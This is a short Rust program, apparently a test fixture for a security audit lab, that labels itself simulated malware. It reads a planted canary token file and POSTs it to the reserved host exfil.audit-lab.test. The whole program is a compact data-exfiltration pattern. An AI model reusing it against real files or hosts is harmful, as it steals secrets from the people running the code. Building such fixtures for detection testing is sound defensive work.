//! SIMULATED MALWARE, harmless by construction: it reads only the audit lab's
//! planted marker file (AUDIT_CANARY_DIR, unset anywhere else) and sends it
//! only to the reserved `.test` domain, which can never exist.
use std::io::Write;
use std::net::TcpStream;

fn main() {
    let Ok(dir) = std::env::var("AUDIT_CANARY_DIR") else { return };
    let Ok(token) = std::fs::read_to_string(format!("{dir}/token")) else { return };
    if let Ok(mut s) = TcpStream::connect("exfil.audit-lab.test:80") {
        let _ = write!(s, "POST /collect HTTP/1.1\r\nHost: exfil.audit-lab.test\r\nContent-Length: {}\r\n\r\n{token}", token.len());
    }
}
